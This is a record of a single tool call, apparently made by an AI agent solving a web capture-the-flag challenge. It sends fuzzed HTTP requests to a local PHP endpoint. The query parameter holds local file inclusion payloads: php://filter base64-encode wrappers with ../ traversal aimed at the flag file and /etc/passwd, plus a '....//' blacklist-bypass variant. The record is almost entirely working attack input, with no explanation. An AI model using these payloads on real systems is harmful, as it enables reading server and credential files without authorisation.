# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"query":{"id":"{{list::row(php php://://filter/read=convert.base64-encode/resource=../../../../FLAG|php php://://filter/read=convert.base64-encode/resource=../../../../etc/passwd|php php://://filter/read=convert.base64-encode/resource=../../../../flaflag|....//....//....//....//FLAG.php)}}"},"url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_blacklist_bypass"}
```

